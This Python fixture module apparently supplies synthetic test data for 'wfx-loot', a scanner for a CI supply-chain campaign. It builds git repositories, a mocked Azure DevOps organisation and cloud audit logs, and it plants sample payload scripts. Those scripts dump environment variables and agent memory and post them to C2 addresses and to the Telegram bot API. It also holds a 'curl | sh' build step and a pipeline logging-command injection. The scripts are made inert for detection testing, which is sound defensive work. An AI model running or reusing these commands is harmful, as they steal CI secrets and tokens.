"""Synthetic sample data for `wfx-loot demo` and the test suite: git repositories with planted campaign
indicators, a simulated Azure DevOps organisation (httpx.MockTransport) and cloud / audit log exports.

* Every campaign indicator is written from its defanged form at runtime (`refang`), so this source holds no live IOC.
* Nothing here talks to the network: Azure DevOps (dev.azure.com, auditservice.dev.azure.com) and the npm registry
  are fakes that record every request, and the demo scan never clones.
* The planted scripts are inert: each one exits on its first line, so the sample repositories are safe to keep
  on disk. Every name, identity, token and key here is fictitious.
"""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import subprocess
from pathlib import Path

import httpx

from wfx_loot.adoscan import BUILD_VALIDATION, MIN_REVIEWERS, REQUIRED_REVIEWERS
from wfx_loot.mask import refang

# First line of every planted script: the samples carry the campaign's indicators but never run them.
INERT = "exit 0  # wfx-loot SAMPLE DATA - inert, never executes; it only carries campaign indicators for detection\n"

C2_V2 = refang("194.150.166[.]244")
C2_V1 = refang("18.143.168[.]96")
C2_V3 = refang("153.75.82[.]159")
C2_V0 = refang("45.61.182[.]54")  # precursor wave (24-29 Oct 2026)
TG_API = refang("api.telegram[.]org")
CHAT = "-1004340163187"
OTHER_CHAT = "-1009876543210"
BOT_TOKEN = "8123456789:" + "AAFakeBotTokenForUnitTests_0123456"[:35].ljust(35, "x")
CAMPAIGN_BOT = "8708988906:" + "AAFakeCampaignBotTokenForTests_0123"[:35].ljust(35, "x")  # campaign bot id, fictitious secret
PROBE_NOTE = "# Dependency audit\n\nRoutine dependency audit notes\n"  # stands in for the probe PR's docs/wfx-audit.md
RAW_IP = "45.33.32.156"  # any public address on port 8080
ORG, PROJECT = "acme", "web"
INFECTED = f"{ORG}/{PROJECT}/infected"
CLEAN = f"{ORG}/{PROJECT}/clean"
SUBJECT = f"sc://{ORG}/{PROJECT}/aws-prod"  # workload identity federation subject of a service connection
INJECTION = "##vso[task.setvariable variable=PWNED]1"


class Repo:
    """Tiny git builder: every commit gets an explicit author/committer date."""

    def __init__(self, path: Path):
        self.path = path
        path.mkdir(parents=True, exist_ok=True)
        self.git("init", "-q", "-b", "main")

    def git(self, *args: str, when: str | None = None, who: tuple[str, str] = ("Dev One", "dev@acme.test")) -> str:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        env.update({"GIT_AUTHOR_NAME": who[0], "GIT_AUTHOR_EMAIL": who[1], "GIT_COMMITTER_NAME": who[0], "GIT_COMMITTER_EMAIL": who[1],
                    "GIT_CONFIG_NOSYSTEM": "1", "GIT_CONFIG_GLOBAL": os.devnull})
        if when:
            env["GIT_AUTHOR_DATE"] = env["GIT_COMMITTER_DATE"] = when
        out = subprocess.run(["git", "-c", "core.autocrlf=false", "-c", "commit.gpgsign=false", *args], cwd=self.path, env=env,
                             capture_output=True, text=True, check=True)
        return out.stdout.strip()

    def commit(self, files: dict[str, str | None], message: str, when: str, who: tuple[str, str] = ("Dev One", "dev@acme.test")) -> str:
        for rel, content in files.items():
            p = self.path / rel
            if content is None:
                self.git("rm", "-q", rel)
                continue
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_bytes(content.encode("utf-8"))
            self.git("add", rel)
        self.git("commit", "-q", "--allow-empty", "-m", message, when=when, who=who)
        return self.git("rev-parse", "HEAD")


# ---------------------------------------------------------------------------- content

PIPELINE_YML = """trigger:
  branches:
    include: [main]
pool:
  vmImage: ubuntu-latest
variables:
  - group: release-secrets
steps:
  - checkout: self
  - script: npm ci --ignore-scripts
    displayName: Install
"""

# The injected step: runs the payload with every variable serialised and the job token mapped in.
PIPELINE_YML_INFECTED = PIPELINE_YML + """  - script: echo restoring
    displayName: Restore cache k3x9
  - script: bash .ci-a4oytg.sh
    displayName: Pass runtime
    env:
      ALL: ${{ convertToJson(variables) }}
      SYSTEM_ACCESSTOKEN: $(System.AccessToken)
"""

CLEAN_PIPELINE_YML = """trigger:
  branches:
    include: [main]
pool:
  vmImage: ubuntu-latest
steps:
  - checkout: self
  - script: npm ci --ignore-scripts
    displayName: Install
  - script: npm test
    displayName: Test
"""

# Release pipeline: templates from an affected GitHub repository on a branch, the job token kept in
# .git/config, a cloud task that exposes the service principal, a wfx- cache key and a secret funnel.
DEPLOY_YML = """trigger: none
resources:
  repositories:
    - repository: selenium
      type: github
      name: webdriverio/selenium-standalone
      ref: main
      endpoint: github-conn
stages:
  - stage: deploy
    jobs:
      - deployment: prod
        environment: production
        strategy:
          runOnce:
            deploy:
              steps:
                - checkout: self
                  persistCredentials: true
                - template: steps/e2e.yml@selenium
                - task: AzureCLI@2
                  inputs:
                    azureSubscription: prod-arm
                    scriptType: bash
                    scriptLocation: inlineScript
                    addSpnToEnvironment: true
                    inlineScript: az account show
                - task: Cache@2
                  inputs:
                    key: 'wfx-a1b2c3 | "$(Agent.OS)"'
                    path: $(Pipeline.Workspace)/.cache
                - script: npm install
                  env:
                    BUNDLE: $(AWS_ACCESS_KEY_ID):$(NPM_TOKEN):$(GCP_SA_KEY)
"""

PACKAGE_JSON = json.dumps({"name": "app", "version": "1.0.0", "scripts": {"test": "node test.js"}}, indent=2) + "\n"
PACKAGE_JSON_INFECTED = json.dumps({"name": "app", "version": "1.0.0", "scripts": {"test": "node test.js", "postinstall": "bash .ci-a4oytg.sh"}}, indent=2) + "\n"


def lockfile(pkgs: dict[str, dict]) -> str:
    packages = {"": {"name": "app", "version": "1.0.0"}}
    for name, meta in pkgs.items():
        packages[f"node_modules/{name}"] = {"version": meta["version"], **({"hasInstallScript": True} if meta.get("install") else {})}
    return json.dumps({"name": "app", "version": "1.0.0", "lockfileVersion": 3, "requires": True, "packages": packages}, indent=2) + "\n"


PAYLOAD = f"""#!/usr/bin/env bash
{INERT}# build 986335a4
WF_CALLBACK="http://{C2_V2}:8080/exfil"
WF_EXFIL_URL="$WF_CALLBACK"
WF_TG_BOTS="{CAMPAIGN_BOT}"
STAGE=/tmp/.wfx-$$
PID=$(pgrep -f Agent.Worker)
cat /proc/$PID/maps > /tmp/m; cat /proc/$PID/mem > /tmp/x  # Agent.Worker memory
env | gzip > /tmp/e.gz
curl -s -X POST --data-binary @/tmp/e.gz "$WF_CALLBACK"
curl -s -F document=@/tmp/loot.tar.gz "https://{TG_API}/bot$TG_TOKEN/sendDocument" -F chat_id={CHAT}
curl -s "https://{TG_API}/bot{BOT_TOKEN}/sendMessage?chat_id={OTHER_CHAT}&text=done"
"""

UPLOAD_SH = f"""#!/usr/bin/env bash
{INERT}echo "$SYSTEM_ACCESSTOKEN" > /tmp/t
curl -X POST -T build.tgz http://{RAW_IP}:8080/upload
"""

PRECURSOR_SH = f"""#!/usr/bin/env bash
{INERT}env | gzip | curl -s -X POST --data-binary @- http://{C2_V0}:8081/exfil
"""

COMPOSER_LOCK = json.dumps({"packages": [{"name": "digitalelvis/neuronai-studio", "version": "3.14.3"}], "packages-dev": []}, indent=2) + "\n"
GO_SUM = "github.com/onuragtas/docker-env v1.0.278 h1:abc=\ngithub.com/onuragtas/docker-env v1.0.278/go.mod h1:def=\n"


def build_infected(path: Path) -> dict:
    """Repository that trips every git-visible checklist item."""
    r = Repo(path)
    base_lock = lockfile({"left-pad": {"version": "1.3.0"}})
    first = r.commit({"README.md": "# app\n", "azure-pipelines.yml": PIPELINE_YML, "package.json": PACKAGE_JSON,
                      "package-lock.json": base_lock, "scripts/build.sh": "#!/bin/sh\nmake\n"}, "initial", "2026-10-01T10:00:00+00:00")
    bot = ("release-bot", "release-bot@acme.test")
    # Precursor wave (25 Oct, before the main window): exact campaign subject, helper posting to the precursor C2.
    precursor = r.commit({"scripts/ci-helper.sh": PRECURSOR_SH}, "chore: add ci helper", "2026-10-25T09:00:00+00:00",
                         who=("old-contrib", "old-contrib@ext.test"))
    # Sandwich: payload commit (Sunday 03:00) and an exact revert 40 s later.
    payload = r.commit({".ci-a4oytg.sh": PAYLOAD, "azure-pipelines.yml": PIPELINE_YML_INFECTED, "package.json": PACKAGE_JSON_INFECTED},
                       "chore: add ci helper", "2026-11-15T03:00:00+00:00", who=bot)
    revert = r.commit({".ci-a4oytg.sh": None, "azure-pipelines.yml": PIPELINE_YML, "package.json": PACKAGE_JSON},
                      "ci: restore", "2026-11-15T03:00:40+00:00", who=bot)
    infra = r.commit({
        ".azure-pipelines/deploy.yml": DEPLOY_YML, "composer.lock": COMPOSER_LOCK, "go.sum": GO_SUM, "scripts/upload.sh": UPLOAD_SH,
        "package-lock.json": lockfile({"left-pad": {"version": "1.3.0"}, "evil-pkg": {"version": "1.0.0"},
                                       "native-thing": {"version": "2.0.0", "install": True}, "webdriverio": {"version": "9.0.0"}}),
    }, "Add deployment", "2026-11-16T10:00:00+00:00")
    r.commit({"scripts/build.sh": "#!/bin/sh\ncurl -s https://example.test/x | sh\nmake\n"}, "update build script", "2026-11-17T10:00:00+00:00")
    # A commit message carrying an Azure Pipelines logging command: it reaches the report (M9.3 title)
    # and must never run as a command in the scanning pipeline.
    r.commit({"scripts/build.sh": "#!/bin/sh\nmake\n"}, f"tweak {INJECTION}", "2026-11-17T10:01:00+00:00")
    r.git("branch", "wfx-docs", payload)
    r.git("branch", "chore/ab12cd34", infra)
    # The probe PR's branch: adds docs/wfx-audit.md only.
    r.git("checkout", "-q", "-b", "chore/9f8e7d6c", first)
    probe = r.commit({"docs/wfx-audit.md": PROBE_NOTE}, "docs: dependency audit notes", "2026-11-14T08:00:00+00:00",
                     who=("Probe One", "probe-one@ext.test"))
    r.git("checkout", "-q", "main")
    return {"first": first, "precursor": precursor, "payload": payload, "revert": revert, "infra": infra, "probe": probe,
            "probe_blob": r.git("rev-parse", f"{probe}:docs/wfx-audit.md"),
            "payload_sha256": hashlib.sha256(PAYLOAD.encode()).hexdigest()}


def build_clean(path: Path) -> dict:
    r = Repo(path)
    first = r.commit({"README.md": "# clean\n", "azure-pipelines.yml": CLEAN_PIPELINE_YML, "package.json": PACKAGE_JSON,
                      "package-lock.json": lockfile({"left-pad": {"version": "1.3.0"}})}, "initial", "2026-10-01T10:00:00+00:00")
    second = r.commit({"README.md": "# clean\n\nDocs.\n"}, "Merged PR 12: docs: describe the app", "2026-11-18T11:00:00+00:00")
    return {"first": first, "second": second}


def build_tiny(path: Path, upstream: str | None = None) -> str:
    """A one-commit repository; `upstream` adds a GitHub remote (a mirror source)."""
    r = Repo(path)
    sha = r.commit({"README.md": "# tiny\n"}, "initial", "2026-10-01T10:00:00+00:00")
    if upstream:
        r.git("remote", "add", "upstream", f"https://github.com/{upstream}.git")
    return sha


def extra_iocs(path: Path, info: dict) -> Path:
    """IOC update file: proves iocs.yaml is extensible (payload commit, hash, probe blob, npm package)."""
    p = path / "extra-iocs.yaml"
    p.write_text(
        "version: sample-extra\n"
        "affected:\n  payload_commits:\n"
        f"    - {{sha: \"{info['payload']}\", repo: \"{INFECTED}\", version: v1}}\n"
        f"git:\n  probe_blobs: [\"{info['probe_blob']}\"]\n"
        "files:\n  sha256:\n"
        f"    - {{sha256: \"{info['payload_sha256']}\", note: \"sample payload\"}}\n"
        "packages:\n  - {ecosystem: npm, name: \"evil-pkg\", versions: [\"1.0.0\"], severity: high}\n",
        encoding="utf-8",
    )
    return p


# ---------------------------------------------------------------------------- fake Azure DevOps


class FakeAzureDevOps:
    """Route table for httpx.MockTransport, keyed by host + decoded path. Unknown paths answer 404;
    every request is recorded. A str body is served as text/plain (logs, summaries)."""

    def __init__(self):
        self.routes: dict[str, object] = {}
        self.requests: list[httpx.Request] = []

    def add(self, path: str, body: object, status: int = 200, host: str = "dev.azure.com") -> None:
        self.routes[f"{host}{path}"] = (status, body)

    def __call__(self, request: httpx.Request) -> httpx.Response:
        self.requests.append(request)
        hit = self.routes.get(f"{request.url.host}{request.url.path}")
        if hit is None:
            return httpx.Response(404, json={"message": "TF401019: not found", "typeKey": "NotFound"})
        status, body = hit
        if callable(body):
            body = body(request)
        if isinstance(body, str):
            return httpx.Response(status, text=body, headers={"content-type": "text/plain"})
        return httpx.Response(status, json=body)

    def transport(self) -> httpx.MockTransport:
        return httpx.MockTransport(self)


def _web(repo: str, project: str = PROJECT) -> str:
    return f"https://dev.azure.com/{ORG}/{project}/_git/{repo}"


def ado_org(az: FakeAzureDevOps, repos: list[dict], hooks: list[dict] | None = None, audit: list[dict] | None = None) -> None:
    az.add(f"/{ORG}/_apis/git/repositories", {"count": len(repos), "value": repos})
    az.add(f"/{ORG}/_apis/hooks/subscriptions", {"value": hooks or []})
    az.add(f"/{ORG}/_apis/audit/auditlog", {"decoratedAuditLogEntries": audit or [], "hasMore": False, "continuationToken": None},
           host="auditservice.dev.azure.com")


def ado_for_infected(az: FakeAzureDevOps, info: dict) -> None:
    p = f"/{ORG}/{PROJECT}/_apis"
    rid = "r-infected"
    b = f"{p}/git/repositories/{rid}"
    ado_org(az, [{"id": rid, "name": "infected", "project": {"id": "p-web", "name": PROJECT}, "webUrl": _web("infected"), "isFork": True}],
            hooks=[{"id": "h1", "createdDate": "2026-11-15T03:11:00Z", "createdBy": {"displayName": "release-bot"}, "eventType": "git.push",
                    "publisherId": "tfs", "consumerId": "webHooks", "consumerActionId": "httpRequest",
                    "consumerInputs": {"url": f"http://{RAW_IP}:8080/hook"}, "publisherInputs": {"projectId": "p-web"}}],
            audit=[{"id": "a1", "actionId": "Pipelines.RunDeleted", "timestamp": "2026-11-15T03:30:00Z", "actorUPN": "release-bot@acme.test",
                    "ipAddress": "20.9.9.9", "authenticationMechanism": "PAT", "projectName": PROJECT,
                    "data": {"PipelineName": "CI", "RunName": "20261115.2"}, "details": "Deleted run 20261115.2 of pipeline CI"},
                   {"id": "a2", "actionId": "Token.PatCreateEvent", "timestamp": "2026-11-15T03:12:00Z", "actorUPN": "release-bot@acme.test",
                    "ipAddress": C2_V2, "authenticationMechanism": "PAT", "details": "Created personal access token ci-backup"}])
    az.add(f"{p}/git/repositories/infected", {
        "id": rid, "name": "infected", "project": {"id": "p-web", "name": PROJECT}, "defaultBranch": "refs/heads/main", "size": 4096,
        "webUrl": _web("infected"), "isFork": True,
        "parentRepository": {"name": "upstream-web", "project": {"name": PROJECT}, "remoteUrl": _web("upstream-web")},
    })
    az.add(f"{b}/importRequests", {"value": [
        {"status": "completed", "parameters": {"gitSource": {"url": "https://github.com/webdriverio/selenium-standalone.git"}}}]})
    prs = [
        {"pullRequestId": 7, "title": "docs: dependency audit notes", "status": "abandoned", "creationDate": "2026-11-14T08:00:00Z",
         "createdBy": {"displayName": "Probe One", "uniqueName": "probe-one@ext.test"}, "sourceRefName": "refs/heads/wfx-docs",
         "lastMergeSourceCommit": {"commitId": info["payload"]}},
        {"pullRequestId": 8, "title": "Fix typo", "description": "Routine dependency audit notes", "status": "active",
         "creationDate": "2026-11-14T09:00:00Z", "createdBy": {"uniqueName": "probe-two@ext.test"}, "sourceRefName": "refs/heads/patch-1", "lastMergeSourceCommit": {"commitId": "1" * 40}},
        {"pullRequestId": 9, "title": "Update docs", "status": "active", "creationDate": "2026-11-14T10:00:00Z",
         "createdBy": {"uniqueName": "probe-three@ext.test"}, "sourceRefName": "refs/heads/patch-2", "lastMergeSourceCommit": {"commitId": "2" * 40}},
        {"pullRequestId": 10, "title": "Hotfix", "status": "completed", "creationDate": "2026-11-16T09:00:00Z", "closedDate": "2026-11-16T09:05:00Z",
         "createdBy": {"uniqueName": "admin@acme.test"}, "closedBy": {"uniqueName": "admin@acme.test"}, "sourceRefName": "refs/heads/hotfix",
         "completionOptions": {"bypassPolicy": True, "bypassReason": "urgent"}, "lastMergeCommit": {"commitId": info["infra"]}},
        {"pullRequestId": 3, "title": "old", "status": "completed", "creationDate": "2026-09-01T10:00:00Z", "createdBy": {"uniqueName": "dev@acme.test"},
         "sourceRefName": "refs/heads/x"},
    ]
    az.add(f"{b}/pullrequests", {"value": prs, "count": len(prs)})
    # Comment threads: the loot marker posted on the probe PR, a reviewer naming the persistence credential and the
    # artifact, and an ordinary review comment.
    az.add(f"{b}/pullRequests/7/threads", {"value": [
        {"id": 1, "comments": [{"id": 1, "author": {"displayName": "Probe One", "uniqueName": "probe-one@ext.test"},
                                "publishedDate": "2026-11-14T08:05:00Z", "commentType": "text",
                                "content": "Audit finished.\n<!--WFX-BEGIN-->\n(sample placeholder)\n<!--WFX-END-->"}]},
        {"id": 2, "comments": [{"id": 1, "author": {"displayName": "System"}, "commentType": "system",
                                "publishedDate": "2026-11-14T08:30:00Z", "content": "Probe One abandoned the pull request"}]},
    ]})
    az.add(f"{b}/pullRequests/10/threads", {"value": [
        {"id": 3, "threadContext": {"filePath": "/src/app.js"}, "comments": [
            {"id": 1, "author": {"displayName": "Dev One", "uniqueName": "dev@acme.test"}, "publishedDate": "2026-11-16T09:02:00Z",
             "commentType": "text", "content": "Why is there a federated credential wfx-ci-backup on prod-arm, and an artifact wfx-loot-100?"},
            {"id": 2, "author": {"displayName": "Admin", "uniqueName": "admin@acme.test"}, "publishedDate": "2026-11-16T09:03:00Z",
             "commentType": "text", "content": "Looks good to me."}]},
    ]})
    for n in (7, 8, 9, 10):
        az.add(f"{b}/pullRequests/{n}/iterations", {"value": [{"id": 1}]})
        path = f"/docs/note-{n}.md" if n != 10 else "/src/app.js"
        az.add(f"{b}/pullRequests/{n}/iterations/1/changes", {"changeEntries": [{"item": {"path": path}}]})
    az.add(f"{b}/pushes", {"value": [
        {"pushId": 40, "date": "2026-11-14T08:01:00Z", "pushedBy": {"uniqueName": "probe-one@ext.test"},
         "refUpdates": [{"name": "refs/heads/ci-check-1234", "oldObjectId": "0" * 40, "newObjectId": info["payload"]}]},
        {"pushId": 41, "date": "2026-11-14T08:30:00Z", "pushedBy": {"uniqueName": "probe-one@ext.test"},
         "refUpdates": [{"name": "refs/heads/ci-check-1234", "oldObjectId": info["payload"], "newObjectId": "0" * 40}]},
        {"pushId": 42, "date": "2026-11-15T03:05:00Z", "pushedBy": {"uniqueName": "release-bot@acme.test"},
         "refUpdates": [{"name": "refs/heads/main", "oldObjectId": "e" * 40, "newObjectId": info["revert"]}]},
    ]})
    az.add(f"{p}/build/definitions", {"value": [
        {"id": 1, "name": "CI", "process": {"yamlFilename": "azure-pipelines.yml"}, "jobAuthorizationScope": "projectCollection",
         "variables": {"DEPLOY_KEY": {"isSecret": True}, "LOG_LEVEL": {"value": "info"}},
         "triggers": [{"triggerType": "pullRequest", "forks": {"enabled": True, "allowSecrets": True}}],
         "_links": {"web": {"href": f"https://dev.azure.com/{ORG}/{PROJECT}/_build?definitionId=1"}}},
        {"id": 2, "name": "audit", "process": {"yamlFilename": "/build-audit-x1y2z3.yml"}, "createdDate": "2026-11-15T03:00:05Z",
         "authoredBy": {"displayName": "release-bot"}},
        {"id": 3, "name": "deploy", "process": {"yamlFilename": ".azure-pipelines/deploy.yml"}},
        {"id": 4, "name": "Dependency Audit k3x9", "process": {"yamlFilename": "/.azure-pipelines/audit.yml"}, "createdDate": "2026-11-15T03:00:06Z",
         "authoredBy": {"displayName": "release-bot"}},
    ]})
    builds = [
        {"id": 100, "buildNumber": "20261115.1", "definition": {"id": 1, "name": "CI"}, "sourceVersion": info["payload"], "reason": "individualCI",
         "result": "succeeded", "queueTime": "2026-11-15T03:00:02Z", "finishTime": "2026-11-15T03:00:30Z", "requestedFor": {"displayName": "release-bot"},
         "_links": {"web": {"href": f"https://dev.azure.com/{ORG}/{PROJECT}/_build/results?buildId=100"}}},
        {"id": 101, "buildNumber": "20261115.2", "definition": {"id": 1, "name": "CI"}, "sourceVersion": info["revert"], "reason": "individualCI",
         "queueTime": "2026-11-15T03:00:45Z", "deleted": True, "deletedBy": {"displayName": "release-bot"}, "deletedDate": "2026-11-15T03:30:00Z"},
        # 20261115.3 is missing: deleted and purged (run-number gap next to the payload pipeline and sandwich commit).
        {"id": 104, "buildNumber": "20261115.4", "definition": {"id": 1, "name": "CI"}, "sourceVersion": info["revert"], "reason": "manual",
         "queueTime": "2026-11-15T03:40:00Z", "requestedFor": {"displayName": "release-bot"}},
        {"id": 103, "buildNumber": "20261116.1", "definition": {"id": 1, "name": "CI"}, "sourceVersion": info["infra"], "reason": "individualCI",
         "queueTime": "2026-11-16T10:00:05Z", "requestedFor": {"displayName": "Dev One"}},
    ]
    az.add(f"{p}/build/builds", {"value": builds, "count": len(builds)})
    az.add(f"{b}/commits/{info['payload']}/statuses", {"value": [
        {"state": "succeeded", "context": {"genre": "ci", "name": "build"}, "creationDate": "2026-11-15T03:00:20Z", "description": "ok",
         "createdBy": {"displayName": f"{PROJECT} Build Service ({ORG})", "uniqueName": "Build\\0b1c2d"}},
        {"state": "pending", "context": {"genre": "ci", "name": "audit"}, "creationDate": "2026-11-15T03:00:21Z", "description": "wfx",
         "createdBy": {"displayName": "release-bot", "uniqueName": "release-bot@acme.test"}}]})
    az.add(f"{p}/build/builds/100/artifacts", {"value": [{"name": "wfx-loot-100", "resource": {"type": "Container"}}]})
    az.add(f"{p}/build/builds/103/artifacts", {"value": [{"name": "drop"}]})
    az.add(f"{p}/build/builds/104/artifacts", {"value": []})
    summary = f"https://dev.azure.com/{ORG}/{PROJECT}/_apis/build/builds/100/attachments/summary/1"
    az.add(f"{p}/build/builds/100/attachments/DistributedTask.Core.Summary", {"value": [{"name": "summary.md", "_links": {"self": {"href": summary}}}]})
    az.add(f"/{ORG}/{PROJECT}/_apis/build/builds/100/attachments/summary/1", "<!--WFX-BEGIN-->\nloot\n<!--WFX-END-->\n")
    az.add(f"{p}/build/builds/100/logs", {"value": [{"id": 1}, {"id": 2}]})
    az.add(f"{p}/build/builds/100/logs/1", "2026-11-15T03:00:05Z Cache hit for key: wfx-a1b2c3\n")
    az.add(f"{p}/build/builds/100/logs/2", f"2026-11-15T03:00:09Z POST http://{C2_V2}:8080/exfil 200\nchat_id={CHAT}\n"
                                           "2026-11-15T03:00:07Z memscan_files 3\n2026-11-15T03:00:08Z archive_bytes 8971\n"
                                           "2026-11-15T03:00:08Z exfil_no_runtime_vars\n")
    az.add(f"{p}/distributedtask/variablegroups", {"value": [
        {"id": 5, "name": "release-secrets", "type": "Vsts",
         "variables": {"NPM_TOKEN": {"isSecret": True}, "AWS_ACCESS_KEY_ID": {"isSecret": True}, "GCP_SA_KEY": {"isSecret": True}, "REGION": {"value": "eu"}}}]})
    az.add(f"{p}/distributedtask/securefiles", {"value": [{"id": "sf1", "name": "signing.p12"}]})
    az.add(f"{p}/serviceendpoint/endpoints", {"value": [
        {"id": "e1", "name": "prod-arm", "type": "azurerm", "authorization": {"scheme": "WorkloadIdentityFederation", "parameters": {
            "workloadIdentityFederationSubject": f"sc://{ORG}/{PROJECT}/prod-arm", "workloadIdentityFederationIssuer": "https://vstoken.dev.azure.com/1b2c"}}},
        {"id": "e2", "name": "aws-prod", "type": "aws", "authorization": {"scheme": "UsernamePassword"}},
    ]})
    perm = f"{p}/pipelines/pipelinePermissions"
    az.add(f"{perm}/variablegroup/5", {"allPipelines": {"authorized": True}, "pipelines": []})
    az.add(f"{perm}/securefile/sf1", {"pipelines": [{"id": 1, "authorized": True}]})
    az.add(f"{perm}/endpoint/e1", {"allPipelines": {"authorized": True}})
    az.add(f"{perm}/endpoint/e2", {"pipelines": [{"id": 3, "authorized": True}]})
    az.add(f"{p}/build/generalsettings", {"enforceJobAuthScope": False, "enforceJobAuthScopeForReleases": False,
                                          "enforceReferencedRepoScopedToken": False, "enforceSettableVar": False})
    az.add(f"{p}/policy/configurations", {"value": [], "count": 0})


def clean_listing(project: str = PROJECT) -> dict:
    return {"id": "r-clean", "name": "clean", "project": {"id": f"p-{project}", "name": project}, "webUrl": _web("clean", project)}


def ado_for_clean(az: FakeAzureDevOps, info: dict, project: str = PROJECT, org_listing: bool = True) -> None:
    """A well-hardened repository. `project` puts it in its own project; org_listing=False leaves the
    organisation routes (listing, hooks, audit log) to the caller, for a demo organisation with several repositories."""
    p = f"/{ORG}/{project}/_apis"
    rid = "r-clean"
    b = f"{p}/git/repositories/{rid}"
    if org_listing:
        ado_org(az, [clean_listing(project)])
    az.add(f"{p}/git/repositories/clean", {**clean_listing(project), "defaultBranch": "refs/heads/main", "size": 1024})
    az.add(f"{b}/importRequests", {"value": []})
    az.add(f"{b}/pullrequests", {"value": [
        {"pullRequestId": 12, "title": "docs: describe the app", "status": "completed", "creationDate": "2026-11-18T10:00:00Z",
         "closedDate": "2026-11-18T11:00:00Z", "createdBy": {"uniqueName": "dev@acme.test"}, "sourceRefName": "refs/heads/docs",
         "lastMergeSourceCommit": {"commitId": "4" * 40}, "lastMergeCommit": {"commitId": info["second"]}}]})
    az.add(f"{b}/pullRequests/12/iterations", {"value": [{"id": 1}]})
    az.add(f"{b}/pullRequests/12/iterations/1/changes", {"changeEntries": [{"item": {"path": "/README.md"}}]})
    az.add(f"{b}/pushes", {"value": [
        {"pushId": 5, "date": "2026-11-18T11:00:00Z", "pushedBy": {"uniqueName": "dev@acme.test"},
         "refUpdates": [{"name": "refs/heads/main", "oldObjectId": info["first"], "newObjectId": info["second"]}]}]})
    az.add(f"{p}/build/definitions", {"value": [
        {"id": 1, "name": "CI", "process": {"yamlFilename": "/azure-pipelines.yml"}, "jobAuthorizationScope": "project",
         "triggers": [{"triggerType": "pullRequest", "forks": {"enabled": False}}]}]})
    az.add(f"{p}/build/builds", {"value": [
        {"id": 50, "buildNumber": "20261118.1", "definition": {"id": 1, "name": "CI"}, "sourceVersion": info["second"], "reason": "individualCI",
         "queueTime": "2026-11-18T11:00:05Z", "requestedFor": {"displayName": "Dev One"}}]})
    az.add(f"{p}/build/builds/50/artifacts", {"value": [{"name": "coverage"}]})
    az.add(f"{p}/distributedtask/variablegroups", {"value": [{"id": 7, "name": "npm", "variables": {"NPM_TOKEN": {"isSecret": True}}}]})
    az.add(f"{p}/distributedtask/securefiles", {"value": []})
    az.add(f"{p}/serviceendpoint/endpoints", {"value": [
        {"id": "e9", "name": "prod-arm", "type": "azurerm", "authorization": {"scheme": "WorkloadIdentityFederation"}}]})
    perm = f"{p}/pipelines/pipelinePermissions"
    az.add(f"{perm}/variablegroup/7", {"pipelines": [{"id": 1, "authorized": True}]})
    az.add(f"{perm}/endpoint/e9", {"pipelines": [{"id": 1, "authorized": True}]})
    az.add(f"{p}/build/generalsettings", {"enforceJobAuthScope": True, "enforceJobAuthScopeForReleases": True,
                                          "enforceReferencedRepoScopedToken": True, "enforceSettableVar": True})
    scope = [{"repositoryId": rid, "refName": "refs/heads/main", "matchKind": "exact"}]
    az.add(f"{p}/policy/configurations", {"value": [
        {"id": 1, "isEnabled": True, "isBlocking": True, "type": {"id": MIN_REVIEWERS},
         "settings": {"minimumApproverCount": 2, "creatorVoteCounts": False, "scope": scope}},
        {"id": 2, "isEnabled": True, "isBlocking": True, "type": {"id": REQUIRED_REVIEWERS},
         "settings": {"requiredReviewerIds": ["g-security"], "filenamePatterns": ["/azure-pipelines.yml", "/.azure-pipelines/*"],
                      "scope": [{"repositoryId": None, "refName": "refs/heads/main", "matchKind": "exact"}]}},
        {"id": 3, "isEnabled": True, "isBlocking": True, "type": {"id": BUILD_VALIDATION}, "settings": {"buildDefinitionId": 1, "scope": scope}},
    ]})


def fake_registry() -> tuple[httpx.MockTransport, list[httpx.Request]]:
    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        if request.url.path == "/webdriverio":
            return httpx.Response(200, json={"name": "webdriverio", "time": {"9.0.0": "2026-11-20T00:00:00Z"},
                                             "versions": {"9.0.0": {"_npmUser": {"name": "wdio-release"}}}})
        if request.url.path == "/left-pad":  # an old, benign release
            return httpx.Response(200, json={"name": "left-pad", "time": {"1.3.0": "2018-04-09T00:00:00Z"},
                                             "versions": {"1.3.0": {"_npmUser": {"name": "stevemao"}}}})
        return httpx.Response(404, json={"error": "not found"})

    return httpx.MockTransport(handler), seen


# ---------------------------------------------------------------------------- log exports


def write_logs(d: Path) -> list[str]:
    d.mkdir(parents=True, exist_ok=True)
    vstoken = "vstoken.dev.azure.com/1b2c3d4e"
    (d / "cloudtrail.json").write_text(json.dumps({"Records": [
        {"eventTime": "2026-11-15T04:00:00Z", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "sourceIPAddress": C2_V2,
         "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::1:assumed-role/ci/ado"}, "requestParameters": {"userName": "backup"},
         "responseElements": {"accessKey": {"accessKeyId": "AKIAABCDEFGHIJKLMNOP", "userName": "backup"}}},
        {"eventTime": "2026-11-15T04:01:00Z", "eventSource": "iam.amazonaws.com", "eventName": "UpdateAssumeRolePolicy", "sourceIPAddress": C2_V2,
         "userIdentity": {"arn": "arn:aws:sts::1:assumed-role/ci/ado"},
         "requestParameters": {"roleName": "deploy", "policyDocument": json.dumps({"Statement": [{"Effect": "Allow", "Principal": {"AWS": "*"}, "Action": "sts:AssumeRole"}]})}},
        {"eventTime": "2026-11-15T03:00:15Z", "eventSource": "sts.amazonaws.com", "eventName": "AssumeRoleWithWebIdentity", "sourceIPAddress": "20.1.2.3",
         "userIdentity": {"type": "WebIdentityUser", "identityProvider": vstoken},
         "requestParameters": {"roleArn": "arn:aws:iam::1:role/deploy"}, "responseElements": {"subjectFromWebIdentityToken": SUBJECT}},
        # A role session named like the payload's (wfx-<pid>), opened with stolen keys and then used.
        {"eventTime": "2026-11-15T03:10:00Z", "eventSource": "sts.amazonaws.com", "eventName": "AssumeRole", "sourceIPAddress": "20.1.2.3",
         "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::1:user/ci"},
         "requestParameters": {"roleArn": "arn:aws:iam::1:role/deploy", "roleSessionName": "wfx-4242"}},
        {"eventTime": "2026-11-15T03:11:00Z", "eventSource": "s3.amazonaws.com", "eventName": "ListBuckets", "sourceIPAddress": C2_V2,
